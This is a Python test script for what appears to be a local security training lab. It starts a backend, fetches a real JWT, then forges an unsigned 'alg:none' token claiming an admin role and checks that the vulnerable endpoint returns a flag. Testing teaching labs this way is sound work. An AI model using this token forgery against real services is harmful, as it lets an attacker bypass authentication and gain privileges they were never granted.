#!/usr/bin/env python3
"""Live test of the JWT workbench flow against the real backend, using the same
operations the JwtTool UI performs: fetch a real token, forge alg:none + admin,
send to the protected endpoint, assert the server issues the flag and marks the
challenge solved. Also asserts the issued token is a real, structured JWT."""
import base64
import json
import os
import subprocess
import sys
import time
import urllib.error
import urllib.request

REPO = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
BASE = "http://127.0.0.1:8095"
S = {"X-Student": "jwt@lab"}
PASS = []
FAIL = []


def call(method, path, body=None, headers=None):
    h = dict(S); h.update(headers or {})
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    try:
        r = urllib.request.urlopen(req, timeout=10)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def b64u(obj):
    return base64.urlsafe_b64encode(json.dumps(obj).encode()).rstrip(b"=").decode()


def check(name, ok, d=""):
    (PASS if ok else FAIL).append(name)
    print(f"[{'PASS' if ok else 'FAIL'}] {name} {d}")


def run():
    # 1. a REAL token is issued (3 segments, decodable header/payload)
    s, b = call("GET", "/api/lab/jwt-none/token")
    tok = json.loads(b)["token"]
    parts = tok.split(".")
    hdr = json.loads(base64.urlsafe_b64decode(parts[0] + "=" * (-len(parts[0]) % 4)))
    pl = json.loads(base64.urlsafe_b64decode(parts[1] + "=" * (-len(parts[1]) % 4)))
    check("jwt-real-token", len(parts) == 3 and hdr.get("alg") == "HS256" and pl.get("role") == "user" and len(parts[2]) > 0,
          f"alg={hdr.get('alg')} role={pl.get('role')}")

    # 2. normal (user) token is rejected by the admin endpoint
    s, b = call("GET", "/api/lab/jwt-none/admin", headers={"Authorization": "Bearer " + tok})
    check("jwt-user-denied", s == 403, f"-> {s}")

    # 3. forge alg:none + role=admin (what the workbench 'rebuild' produces) and send
    forged = b64u({"alg": "none", "typ": "JWT"}) + "." + b64u({"sub": "student", "role": "admin"}) + "."
    s, b = call("GET", "/api/lab/jwt-none/admin", headers={"Authorization": "Bearer " + forged})
    ok = s == 200 and "FLAG{" in b
    check("jwt-forge-admin", ok, f"-> {s}")

    # 4. server marked it solved (server-side, not UI)
    s, b = call("GET", "/api/challenges/jwt-none")
    check("jwt-solved-serverside", json.loads(b).get("status") == "solved")


def main():
    env = dict(os.environ, LAB_DATA_DIR=os.path.join(REPO, "lab_data_jwt"), BIND_HOST="127.0.0.1",
               PORT="8095", EMBED_INTERNAL_SERVICE="0", INSTRUCTOR_KEY="k")
    subprocess.run(["rm", "-rf", env["LAB_DATA_DIR"]])
    srv = subprocess.Popen(["python3", "run.py"], cwd=REPO, env=env,
                            stdout=open(os.path.join(REPO, "jwt.log"), "w"), stderr=subprocess.STDOUT)
    try:
        for _ in range(40):
            try:
                urllib.request.urlopen(BASE + "/api/health", timeout=1); break
            except Exception:
                time.sleep(0.3)
        run()
    finally:
        srv.terminate()
        try:
            srv.wait(timeout=5)
        except subprocess.TimeoutExpired:
            srv.kill()
    print(f"\n{len(PASS)} OK, {len(FAIL)} failed")
    if FAIL:
        sys.exit(1)


if __name__ == "__main__":
    main()
